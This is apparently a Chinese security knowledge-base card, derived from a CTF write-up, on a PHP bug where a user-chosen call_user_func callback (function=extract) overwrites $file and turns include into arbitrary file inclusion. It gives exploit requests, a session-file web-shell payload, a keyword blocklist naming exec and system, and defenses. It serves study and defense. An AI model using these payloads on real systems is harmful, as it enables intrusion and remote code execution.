---
id: web-php-file-inclusion-call-user-func-extract-get-file-overwrite
title: call_user_func($func, $_GET) 回调名可控：function=extract 让 extract($_GET) 覆盖 $file 变量，include($file) 变任意文件包含（php://filter 读源码），默认 filters 关键词黑名单形同虚设
type: scenario
domain: web
path: web/php/file-inclusion
technique: call-user-func-extract-get-overwrite-file-include
tags:
- php
- file-inclusion
- lfi
- extract
- variable-overwrite
- call-user-func
- php-filter
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1403
  verified_at: '2026-12-20T02:52:29+08:00'
  notes: 已对照原文及图1 核对：index.php 的 call_user_func($func,$_GET)+include($file) 模板、filters 关键词黑名单、function=extract 用 extract($_GET) 覆盖 $file、php://filter/read=convert.base64-encode 读源码、open_basedir /var/www/html:/tmp、session_start&save_path 落 session 到 web 根（图1 显示 sess_ 文件与 name|s:16:"<?php phpinfo();"）、PHP 7.2 无法动态调用 extract 而 7.0 可以，均与原文一致。未实际复现。
url: /docs/web/php/file-inclusion/web-php-file-inclusion-call-user-func-extract-get-file-overwrite/
draft: false
kb_aliases:
- call_user_func extract
- extract 覆盖 $file
- function=extract
- 变量覆盖任意文件包含
- call_user_func 可控回调
- php://filter 读源码
- filters 关键词黑名单
- extract 绕过 filters
---

## 一句话结论

代码把 `call_user_func($func, $_GET)` 的 `$func` 直接取自 `$_GET['function']`，而紧随其后的 `include($file)` 用的 `$file` 又是普通局部变量：传 `function=extract` 就等于执行 `extract($_GET)`，GET 里的 `file=...` 被注册成同名变量覆盖 `$file`，`include($file)` 随之变成任意文件包含（`php://filter/read=convert.base64-encode/resource=./function.php` 读源码，或包含会话文件/临时文件进一步 getshell）。原本想用默认回调 `filters($_GET)`（黑名单 `eval|assert|exec|passthru|glob|system|popen`）拦关键词，但回调名可控后 `filters` 根本不会被调用，形同虚设。

## 原理

- **漏洞模板（原文 index.php）**：
  ```php
  $file = 'function.php';
  $func = isset($_GET['function'])?$_GET['function']:'filters';
  call_user_func($func,$_GET);
  include($file);
  session_start();
  $_SESSION['name'] = $_POST['name'];
  ```
- **回调名可控**：`$func` 来自客户端且无白名单，`call_user_func($func, $_GET)` 等价于调用 `$func($_GET)`。默认的 `filters($data)` 只是遍历 `$_GET` 各值，命中 `/eval|assert|exec|passthru|glob|system|popen/i` 就 die——一个只扫 GET 值的关键词黑名单；传 `function=extract` 时调用的是 PHP 内置 `extract($_GET)`，`filters` 不会执行，黑名单被绕开（且它也不扫 POST）。
- **extract 变量覆盖**：`extract($_GET)` 把数组键当变量名注册进当前符号表，`$_GET['file']` 使 `$file = $_GET['file']`，覆盖前面 `$file='function.php'`；随后 `include($file)` 包含任意路径。攻击者只需在 URL 里加 `file` 参数，无需任何写文件能力。
- **可包含目标**：`php://filter/read=convert.base64-encode/resource=./function.php`（或 admin.php）读源码；`/tmp/sess_<PHPSESSID>` 会话文件（同模板里有 `$_SESSION['name']=$_POST['name']` 可控写入，可用 `function=session_start&save_path=...` 把会话落到可包含目录）；`/tmp/phpXXXXXX` 上传临时文件等。
- **open_basedir 不是终点**：模板里 `ini_set('open_basedir', '/var/www/html:/tmp')` 限制了可包含根目录，但源码与 /tmp 都在允许范围内，php://filter 读允许目录内的文件仍成立。
- **版本边界**：原文提到最初环境 PHP 7.2 时 `extract` 无法被 `call_user_func` 动态调用（报错、利用不成功），主办方把环境换回 PHP 7.0 后才可用——`extract` 能否经 call_user_func 动态调用与 PHP 版本有关，实际遇到需按版本实测。

## 触发条件

- 应用用 `call_user_func($func, ...)` 或可变函数，且 `$func` 来自用户输入（`$_GET['function']` 等），没有白名单。
- 后续对用户可控数组做 `extract($_GET|$_REQUEST)`（或等价变量注册），且与之后 `include`/`require` 用到的变量名（如 `$file`）可撞名。
- 存在 `include($file)` / `require($file)`/`include_once`，路径变量可被覆盖。
- PHP 版本允许 call_user_func 动态调用 extract（原文 7.0 可用、7.2 不行）。

## 利用步骤

1. 找到形如 `$func=$_GET['function']; call_user_func($func,$_GET); include($file);` 的入口。
2. 发 `GET /?function=extract&file=php://filter/read=convert.base64-encode/resource=./function.php`：`call_user_func('extract', $_GET)` → `extract($_GET)` → `$file` 被覆盖 → `include($file)` 输出 base64。
3. base64 解码得 function.php 源码（看到默认回调 filters 的关键词黑名单），并同样读 admin.php 等源码；确认后面的 session 逻辑。
4. 若要 getshell，走会话路线：`?function=session_start&save_path=/tmp`（或 web 根）改会话文件落盘目录，POST `name=<?php echo "aaa";system($_GET[x]);?>`，再用 `?function=extract&file=/tmp/sess_<PHPSESSID>&x=<cmd>` 包含执行；或走临时文件路线包含 `/tmp/phpXXXXXX`。
5. 读文件时不需要任何 payload：直接由 `$_GET['file']` 决定包含目标。

## PoC

```php
// index.php（原文，漏洞模板）
<?php
    highlight_file(__FILE__);
    error_reporting(0);
    ini_set('open_basedir', '/var/www/html:/tmp');
    $file = 'function.php';
    $func = isset($_GET['function'])?$_GET['function']:'filters';
    call_user_func($func,$_GET);
    include($file);
    session_start();
    $_SESSION['name'] = $_POST['name'];
    if($_SESSION['name']=='admin'){ header('location:admin.php'); }
?>
```

```php
// function.php 中被绕开的默认回调：只扫 $_GET 值的关键词黑名单
function filters($data){
    foreach($data as $key=>$value){
        if(preg_match('/eval|assert|exec|passthru|glob|system|popen/i',$value)){
            die('Do not hack me!');
        }
    }
}
```

```text
# 覆盖 $file 读源码（响应里 base64 解码即可）
GET /?function=extract&file=php://filter/read=convert.base64-encode/resource=./function.php HTTP/1.1

# 等价 PHP 语义：
#   call_user_func('extract', $_GET)  ->  extract($_GET)  ->  $file = $_GET['file']
#   include($file)
```

## 变体与关联

- 同模板的另外两条路线（见 web/php/file-inclusion 下既有「session_start options 覆盖 save_path」卡：`function=session_start&save_path=/tmp` 改会话保存目录 + `$_SESSION['name']` 写码 + function=extract 包含 session 文件，open_basedir 下可行）、[[web-php-file-inclusion-strip-tags-segfault-tmp-upload-dirlist]]（同用 function=extract 包含 `php://filter/string.strip_tags/resource=...` 触发 PHP7 段错误留 /tmp/phpXXXXXX 再包含）。
- 关联：[[web-php-var-overwrite-extract-get-file-get-contents-empty-loose-compare]]、[[ctf-web-extract-get-php-input-variable-variable-flag-read]]（extract($_GET) 变量覆盖的一般形态）、[[web-php-file-inclusion-framework-view-extract-template-path-override]]、[[web-php-file-inclusion-yii-renderphpfile-extract-file-overwrite]]（框架视图 extract 变量覆盖骨架）。
- 变体：`function=parse_str`/`mb_parse_str` 等其它内置函数当回调；若 filters 被改成对任何回调都预先扫关键词，则需换不含黑名单词的伪协议或编码绕过。
- 边界：`function` 是否白名单/禁用；extract 能否经 call_user_func 动态调用随 PHP 版本变化（原文 7.2 不行、7.0 可以）；覆盖的变量名要与 `include` 用的名字一致；open_basedir 会限制可包含路径（web 根与 /tmp 仍在范围）。

## 检测与防御

- 审计：grep `call_user_func` / `$func(` 且函数名来自 `$_GET`/`$_POST`；grep `extract($_GET|$_REQUEST)`、`parse_str` 后紧接 `include`/`require`；grep 默认回调里的关键词黑名单——回调名可控时黑名单不起作用。
- 防御：回调函数名走白名单数组；不要对用户输入数组 extract；include 用固定白名单 + realpath 校验；同时保留 open_basedir、关闭 allow_url_include。
- 检测：请求同时出现 `function=extract`、`file=php://filter`、`file=/tmp/sess_`、`file=/tmp/php` 等参数；异常的文件包含告警（包含非常规源码/临时文件路径）。
